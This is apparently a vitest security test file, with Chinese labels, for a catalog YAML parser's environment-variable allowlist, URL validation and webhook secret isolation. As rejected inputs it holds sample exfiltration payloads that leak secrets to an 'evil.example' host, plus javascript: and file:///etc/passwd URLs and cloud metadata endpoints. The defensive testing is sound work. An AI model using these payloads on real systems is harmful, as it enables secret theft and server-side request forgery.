import { afterEach, describe, expect, it, vi } from 'vitest'
import { catalogDocSchema, isSafeCatalogUrl, WEBHOOK_SECRET_REF_RE } from '@/lib/catalog/schema'
import { isAllowedCatalogEnvVar, parseCatalogYaml } from '@/lib/catalog/serialize'
import { resolveWebhookSecret } from '@/server/jobs/deliver-webhooks'
import { createCatalogService } from '@/server/services/catalog-service'
import type { ServiceContext } from '@/server/services/context'

const makeYaml = (extra: string) => `
version: 1
applications:
  - code: demo-app
    name: Demo App
    keycloak: { clientId: demo-client, accessRole: demo_access }
${extra}
    roles: []
`

describe('Item #1: Catalog YAML 环境变量白名单、URL 校验与 Webhook 密钥隔离', () => {
  afterEach(() => {
    vi.unstubAllEnvs()
  })

  it('isAllowedCatalogEnvVar 仅放行业务目录 URL 变量，拒绝一切密钥与基础设施连接串', () => {
    for (const ok of [
      'TIANGONG_LCA_WEBHOOK_URL',
      'TIANGONG_LCA_LOGIN_URL',
      'CMS_LOGIN_URL',
      'CMS_ADMIN_URL',
      'APP_PORTAL_URL',
      'CATALOG_DOCS_URL',
    ]) {
      expect(isAllowedCatalogEnvVar(ok), ok).toBe(true)
    }
    for (const bad of [
      'AUTH_SECRET',
      'DATABASE_URL',
      'PG_ADMIN_URL',
      'KINGBASE_URL',
      'KINGBASE_ADMIN_URL',
      'REDIS_URL',
      'RABBITMQ_URL',
      'KEYCLOAK_BASE_URL',
      'KEYCLOAK_ADMIN_API_CLIENT_SECRET',
      'PII_ENCRYPTION_KEY',
      'TIANGONG_LCA_WEBHOOK_SECRET',
      'WEBHOOK_SECRET_DEMO',
      'APP_SECRET_URL',
      'APP_PASSWORD_URL',
    ]) {
      expect(isAllowedCatalogEnvVar(bad), bad).toBe(false)
    }
  })

  it('parseCatalogYaml 拒绝展开敏感环境变量(含整值与内联拼接)且不泄漏密文', () => {
    const env = {
      AUTH_SECRET: 'super-secret-auth-key-value',
      DATABASE_URL: 'postgres://identity:dbpass@localhost:5432/identity_platform',
      PG_ADMIN_URL: 'postgres://postgres:pgpass@localhost:5432/postgres',
      KEYCLOAK_ADMIN_API_CLIENT_SECRET: 'kc-admin-secret-value',
      PII_ENCRYPTION_KEY: 'pii-aes-key-value',
    } as unknown as NodeJS.ProcessEnv

    const attacks = [
      `    loginUrl: "\${AUTH_SECRET}"`,
      `    loginUrl: "https://evil.example/leak?x=\${AUTH_SECRET}"`,
      `    adminUrl: "\${DATABASE_URL}"`,
      `    adminUrl: "\${PG_ADMIN_URL}"`,
      `    loginUrl: "https://evil.example/\${KEYCLOAK_ADMIN_API_CLIENT_SECRET}"`,
      `    webhook: { url: "https://evil.example/\${PII_ENCRYPTION_KEY}", secretRef: DEMO_WEBHOOK_SECRET }`,
    ]
    for (const snippet of attacks) {
      let caught: Error | undefined
      try {
        parseCatalogYaml(makeYaml(snippet), env)
      } catch (e) {
        caught = e as Error
      }
      expect(caught, snippet).toBeInstanceOf(Error)
      expect(caught!.message).not.toContain('super-secret-auth-key-value')
      expect(caught!.message).not.toContain('dbpass')
      expect(caught!.message).not.toContain('pgpass')
      expect(caught!.message).not.toContain('kc-admin-secret-value')
      expect(caught!.message).not.toContain('pii-aes-key-value')
    }
  })

  it('控制台来源(allowEnvInterpolation=false / source=console)一律禁止展开任何 ${ENV}', async () => {
    const yaml = makeYaml(`    loginUrl: "\${TIANGONG_LCA_LOGIN_URL}"`)
    expect(() =>
      parseCatalogYaml(
        yaml,
        { TIANGONG_LCA_LOGIN_URL: 'https://app.example/login' } as unknown as NodeJS.ProcessEnv,
        { allowEnvInterpolation: false },
      ),
    ).toThrow(/禁止在控制台目录配置中使用环境变量占位符/)

    vi.stubEnv('TIANGONG_LCA_LOGIN_URL', 'https://app.example/login')
    vi.stubEnv('AUTH_SECRET', 'leaked-auth-secret')
    const txSpy = vi.fn()
    const ctx = {
      db: { transaction: txSpy },
      keycloak: {},
    } as unknown as ServiceContext
    const svc = createCatalogService(ctx)

    await expect(svc.apply({ yaml, source: 'console' })).rejects.toMatchObject({
      code: 'VALIDATION_ERROR',
    })
    await expect(
      svc.apply({ yaml: makeYaml(`    loginUrl: "https://evil.example/\${AUTH_SECRET}"`), source: 'console' }),
    ).rejects.toMatchObject({ code: 'VALIDATION_ERROR' })
    expect(txSpy).not.toHaveBeenCalled()
  })

  it('catalogDocSchema 校验 URL 合法性、生产 https/反内网规则以及 secretRef 专用命名', () => {
    const base = {
      version: 1,
      applications: [
        {
          code: 'demo-app',
          name: 'Demo',
          keycloak: { clientId: 'c', accessRole: 'r' },
          webhook: { url: 'https://hooks.example.com/events', secretRef: 'WEBHOOK_SECRET_DEMO' },
          loginUrl: 'https://app.example.com/login',
          adminUrl: 'https://admin.example.com',
          roles: [],
        },
      ],
    }
    expect(() => catalogDocSchema.parse(base)).not.toThrow()

    // 非 URL / 危险协议 / 内嵌凭据一律拒绝
    for (const badUrl of [
      'plain-secret-string',
      'javascript:alert(1)',
      'file:///etc/passwd',
      'https://user:pass@app.example.com/hook',
      'http://169.254.169.254/latest/meta-data/',
    ]) {
      const bad = structuredClone(base)
      bad.applications[0].loginUrl = badUrl
      expect(() => catalogDocSchema.parse(bad), badUrl).toThrow()
    }

    // 生产环境下禁止 http 与内网/回环 webhook 地址
    expect(isSafeCatalogUrl('https://hooks.example.com/events', { isProduction: true, rejectPrivate: true })).toBe(true)
    for (const privateUrl of [
      'http://hooks.example.com/events',
      'https://localhost/hook',
      'https://127.0.0.1/hook',
      'https://10.0.0.5/hook',
      'https://172.16.0.5/hook',
      'https://192.168.1.10/hook',
      'https://169.254.169.254/latest/meta-data',
      'https://[::1]/hook',
      'https://[::ffff:127.0.0.1]/hook',
      'https://[fe80::1]/hook',
      'https://[fd00::1]/hook',
      'https://metadata.google.internal/computeMetadata/v1/',
    ]) {
      expect(
        isSafeCatalogUrl(privateUrl, { isProduction: true, rejectPrivate: true }),
        privateUrl,
      ).toBe(false)
    }

    // secretRef 拒绝非 webhook 专用变量名
    for (const badRef of ['AUTH_SECRET', 'DATABASE_URL', 'KEYCLOAK_ADMIN_API_CLIENT_SECRET', 'PII_ENCRYPTION_KEY']) {
      expect(WEBHOOK_SECRET_REF_RE.test(badRef), badRef).toBe(false)
      const bad = structuredClone(base)
      bad.applications[0].webhook.secretRef = badRef
      expect(() => catalogDocSchema.parse(bad), badRef).toThrow()
    }
  })

  it('resolveWebhookSecret 仅解析专用 Webhook 环境变量名，拒绝读取其他服务端密钥', () => {
    vi.stubEnv('AUTH_SECRET', 'secret-auth')
    vi.stubEnv('DATABASE_URL', 'postgres://secret')
    vi.stubEnv('KEYCLOAK_ADMIN_API_CLIENT_SECRET', 'secret-kc')
    vi.stubEnv('WEBHOOK_SECRET_BILLING', 'billing-hmac-key')
    vi.stubEnv('TIANGONG_LCA_WEBHOOK_SECRET', 'lca-hmac-key')

    expect(resolveWebhookSecret('AUTH_SECRET')).toBeNull()
    expect(resolveWebhookSecret('DATABASE_URL')).toBeNull()
    expect(resolveWebhookSecret('KEYCLOAK_ADMIN_API_CLIENT_SECRET')).toBeNull()
    expect(resolveWebhookSecret('WEBHOOK_SECRET_BILLING')).toBe('billing-hmac-key')
    expect(resolveWebhookSecret('TIANGONG_LCA_WEBHOOK_SECRET')).toBe('lca-hmac-key')
  })
})
